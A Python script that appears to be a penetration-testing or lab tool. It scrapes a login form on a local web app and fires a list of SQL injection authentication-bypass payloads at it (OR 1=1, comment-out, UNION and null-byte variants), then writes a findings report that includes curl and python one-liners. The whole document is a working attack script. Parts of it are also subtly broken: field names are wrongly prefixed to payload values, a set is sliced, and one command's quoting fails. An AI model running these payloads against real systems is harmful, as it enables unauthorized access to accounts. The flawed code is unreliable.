import requests
import re
from bs4 import BeautifulSoup
import time

base_url = "http://127.0.0.1:3000"

def analyze_login_page():
    print("=" * 60)
    print("STEP 1: Analyzing Login Page Structure")
    print("=" * 60)
    
    # Fetch login page
    resp = requests.get(f"{base_url}/login")
    print(f"Status Code: {resp.status_code}")
    print(f"Response Length: {len(resp.text)} bytes")
    
    # Parse HTML to find form elements
    soup = BeautifulSoup(resp.text, 'html.parser')
    
    # Find all forms
    forms = soup.find_all('form')
    print(f"\nFound {len(forms)} form(s)")
    
    for i, form in enumerate(forms):
        action = form.get('action', '#')
        method = form.get('method', 'GET').upper()
        print(f"\nForm {i+1}:")
        print(f"  Action: {action}")
        print(f"  Method: {method}")
        
        # Find inputs
        inputs = form.find_all('input')
        print(f"  Inputs found: {len(inputs)}")
        for inp in inputs:
            name = inp.get('name', '')
            inp_type = inp.get('type', 'text')
            placeholder = inp.get('placeholder', '')
            id_attr = inp.get('id', '')
            print(f"    - name='{name}' type='{inp_type}' id='{id_attr}'")
    
    # Also check for input tags outside forms
    all_inputs = soup.find_all('input')
    print(f"\nAll input elements on page: {len(all_inputs)}")
    for inp in all_inputs:
        name = inp.get('name', '')
        inp_type = inp.get('type', 'text')
        if name:
            print(f"  name='{name}' type='{inp_type}'")
    
    # Check for JSON API endpoints or data attributes
    api_patterns = re.findall(r'https?://[^\s"<>]+(?:api|login|auth)', resp.text)
    if api_patterns:
        print(f"\nPotential API patterns found: {len(api_patterns)}")
        for p in set(api_patterns)[:5]:
            print(f"  - {p}")
    
    # Check for hidden inputs
    hidden = soup.find_all('input', {'type': 'hidden'})
    if hidden:
        print(f"\nHidden inputs: {len(hidden)}")
        for h in hidden:
            name = h.get('name', '')
            value = h.get('value', '')
            print(f"  - name='{name}' value='{value[:30] if value else ''}'")
    
    # Save full page for reference
    with open('/tmp/login_full.html', 'w') as f:
        f.write(resp.text)
    print(f"\n[*] Full login page saved to /tmp/login_full.html")
    
    return soup, resp.text

def test_login_form(soup, html_content):
    print("\n" + "=" * 60)
    print("STEP 2: Testing Login with SQL Injection")
    print("=" * 60)
    
    session = requests.Session()
    
    # Determine form action
    forms = soup.find_all('form')
    if forms:
        login_action = forms[0].get('action', '/login')
        login_method = forms[0].get('method', 'POST').upper()
        login_url = f"{base_url}{login_action}" if not login_action.startswith('http') else login_action
    else:
        login_url = f"{base_url}/login"
        login_method = "POST"
    
    print(f"Target URL: {login_url}")
    print(f"Method: {login_method}")
    
    # Find actual form field names
    inputs = soup.find_all('input')
    username_field = None
    password_field = None
    
    for inp in inputs:
        name = inp.get('name', '').lower()
        inp_type = inp.get('type', 'text').lower()
        
        if not username_field and any(x in name for x in ['user', 'login', 'email', 'username']):
            username_field = inp.get('name')
        elif inp_type == 'password' or 'pass' in name:
            password_field = inp.get('name')
    
    # Default field names if not found
    if not username_field:
        username_field = 'username'
    if not password_field:
        password_field = 'password'
    
    print(f"Username field: {username_field}")
    print(f"Password field: {password_field}")
    
    # SQL Injection payloads
    sqli_payloads = [
        # Basic OR 1=1 bypasses
        (f"{username_field}=\' or \'1\'=\'1", f"{password_field}=\' or \'1\'=\'1",
         "Basic OR 1=1"),
        (f"{username_field}='admin'--", f"{password_field}=anything",
         "Comment out password"),
        (f"{username_field}=admin--", f"{password_field}=x",
         "Admin with comment"),
        # Hash style
        (f"{username_field}=admin'#", f"{password_field}=x",
         "Hash comment"),
        # Union-based
        (f"{username_field}=admin' UNION SELECT NULL,NULL--", 
         f"{password_field}=x",
         "Union injection"),
        # Always true
        (f"{username_field}='' OR '1'='1", f"{password_field}=anything",
         "OR 1=1 variant"),
        # Null byte
        (f"{username_field}=admin%00", f"{password_field}=x",
         "Null byte injection"),
    ]
    
    results = []
    
    for username, password, desc in sqli_payloads:
        print(f"\n[TEST] {desc}")
        print(f"  Username: {username[:50]}...")
        print(f"  Password: {password[:50]}...")
        
        try:
            data = {username_field: username, password_field: password}
            resp = session.post(login_url, data=data, allow_redirects=False)
            
            status = resp.status_code
            length = len(resp.text)
            redirect = resp.is_redirect
            location = resp.headers.get('Location', 'N/A')
            
            print(f"  Status: {status}")
            print(f"  Length: {length} bytes")
            print(f"  Redirect: {redirect}")
            if redirect and location != 'N/A':
                print(f"  Location: {location}")
            
            # Check for successful indicators
            content = resp.text.lower()
            success_indicators = [
                'welcome', 'dashboard', 'admin', 'success', 
                'logged in', 'redirect', 'session'
            ]
            failed_indicators = [
                'invalid', 'error', 'failed', 'incorrect', 'access denied'
            ]
            
            success_match = any(ind in content for ind in success_indicators)
            failed_match = any(ind in content for ind in failed_indicators)
            
            result_status = "POTENTIAL SUCCESS" if (redirect or success_match) else "FAILED"
            if redirect:
                result_status = "REDIRECT - POTENTIAL SUCCESS"
            
            print(f"  Result: {result_status}")
            
            results.append({
                'payload': desc,
                'username': username,
                'password': password,
                'status': status,
                'length': length,
                'redirect': redirect,
                'location': location,
                'success': result_status == "POTENTIAL SUCCESS" or redirect
            })
            
            if redirect:
                print(f"\n!!! POTENTIAL AUTH BYPASS FOUND !!!")
                break
                
        except Exception as e:
            print(f"  Error: {str(e)[:100]}")
    
    return results, session

# Run analysis
soup, html = analyze_login_page()
test_results, session = test_login_form(soup, html)

# Generate report
print("\n" + "=" * 60)
print("STEP 3: Report Generation")
print("=" * 60)

with open('/tmp/sqli_findings.txt', 'w') as f:
    f.write("SQL INJECTION PENETRATION TEST REPORT\n")
    f.write("Target: http://127.0.0.1:3000/login\n")
    f.write(f"Date: {time.strftime('%Y-%m-%d %H:%M:%S')}\n")
    f.write("=" * 60 + "\n\n")
    
    f.write("EXECUTION COMMANDS:\n")
    f.write("1. cd /home/attacker\n")
    f.write('2. python3 -c "import requests; import sys; payload = {"username": \'admin--\', "password": \'x\'}; r = requests.post("http://127.0.0.1:3000/login", data=payload); print(r.status_code, len(r.text))"\n')
    f.write('3. curl -X POST http://127.0.0.1:3000/login -d "username=admin--&password=x" -v\n')
    f.write('\n')
    
    success_found = [r for r in test_results if r['success']]
    if success_found:
        f.write("SUCCESSFUL PAYLOADS:\n")
        for r in success_found:
            f.write(f"- {r['payload']}\n")
            f.write(f"  Status: {r['status']}, Length: {r['length']}, Redirect: {r['redirect']}\n")
    else:
        f.write("No successful SQL injection bypasses found.\n")
    
    f.write(f"\nTOTAL TESTS: {len(test_results)}\n")

print("[*] Report saved to /tmp/sqli_findings.txt")
